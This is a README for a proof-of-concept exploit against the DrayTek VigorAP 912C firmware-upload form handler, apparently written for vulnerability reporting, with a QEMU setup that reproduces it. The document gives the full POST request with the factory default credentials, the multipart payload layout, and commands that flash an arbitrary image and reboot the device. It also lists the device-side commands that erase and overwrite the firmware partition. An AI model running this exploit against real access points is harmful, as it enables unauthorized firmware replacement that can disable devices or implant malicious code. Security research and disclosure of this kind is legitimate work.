# PoC — DrayTek VigorAP 912C v1.4.15 (B14-10): `POST /goform/setFwbyApm`

## setFwbyApm_poc.py — HTTP client

Pure Python 3 (stdlib only). Talks to the vendor `goahead` form handler `setFwbyApm`
(`/bin/goahead` @0x460634) that the APM (central management / mesh) feature uses to push firmware.

```
# 1) harmless checks - nothing is staged or written:
#    no credentials / wrong password / password in the wrong Basic field -> 401 "APM Unauthorized"
#    admin:admin with a wrong chunk number (fwsnum=1)                  -> 500 + "serial number error" on the device console
python3 setFwbyApm_poc.py --host 192.168.1.2 --check-only

# 2) the real thing: flashes a 64 KiB text "image" (NOT a valid firmware) and reboots the AP
python3 setFwbyApm_poc.py --host 192.168.1.2 --size 65536
python3 setFwbyApm_poc.py --host 192.168.1.2 --image crafted.bin        # --user/--password to override admin/admin
```
Options: `--port` (80), `--user` / `--password` (HTTP Basic, default admin/admin = factory default),
`--seq` (chunk counter, 0 for the first request), `--out DIR` (request/response dumps).

Request built by the script (single chunk, `fwtmplen == fwlen`):

```
POST /goform/setFwbyApm HTTP/1.0
Host: 192.168.1.2
Content-Type: application/x-www-form-urlencoded
Authorization: Basic YWRtaW46YWRtaW4=

fwlen=<N>&fwtmplen=<N>&fwsnum=0&data=<urlencoded base64 of N bytes>
```
The N staged bytes must be a multipart body; the handler writes everything after the blank line
of the first part into the firmware partition:

```
------B14PoCBoundary7d1e5a\r\n
Content-Disposition: form-data; name="filename"; filename="poc.bin"\r\n
Content-Type: application/octet-stream\r\n
\r\n
<PAYLOAD>\r\n
------B14PoCBoundary7d1e5a--\r\n
```

Device side (all observed in QEMU, see `../emulation_evidence/poc_run/`):

```
killall dray_apm ; syslog "[APM] Do APM Firmware Upgrade."
killall -36 goahead                        (SIGRTMIN+2)
mtd erase firmware
dd if=/var/apmtempfw ibs=1 skip=<off> | mtd -n write - firmware
dray_alert_event -sr "Reboot AP (APM)" ; sleep 3 && reboot &
```

## emu/ — full-system QEMU reproduction

| file | purpose |
|---|---|
| `poc_emu.py` | driver: builds an initramfs from the vendor squashfs tree, boots `qemu-system-mips -M malta`, waits for goahead, runs the PoC over the forwarded port, collects serial logs |
| `guest-init-poc.sh` | ramdisk `/init` (derived from `../emulation_evidence/guest-init.sh`): mounts, creates the emulated MTD partitions, starts the vendor boot chain, monitors flash/syslog on the 2nd UART |
| `mtd_poc.c` | `LD_PRELOAD` shim giving the vendor code two volatile MTD partitions: `/dev/mtd0` "Config" (1 MiB) and `/dev/mtd1` "firmware" (16 MiB RAM file) |
| `guest-reboot.sh` | replaces `/sbin/reboot` in the ramdisk: logs the requesting process chain instead of rebooting (from `../emulation_evidence/`) |

```
export PATH=$HOME/.conda/envs/iotverify/bin:$PATH
R=~/FirmwareUpdateAudit/cve_reports/DrayTek/VigorAP_912C__B14-10
mkdir -p $R/_work/extract
unzip -p "VigorAP 912C_v1.4.15.zip" ap912c_g1765_1415.all > $R/_work/extract/ap912c_g1765_1415.all
unsquashfs -offset 1507328 -d $R/_work/extract/rootfs $R/_work/extract/ap912c_g1765_1415.all
python3 $R/poc/emu/poc_emu.py $R poc        # ~75 s; logs in $R/_work/emu/ ; delete _work afterwards
```
Modes: `poc` (auth checks + upload), `check` (auth checks only), `altcheck` (guest changes the admin
password with `nvram_set`, then auth checks only).
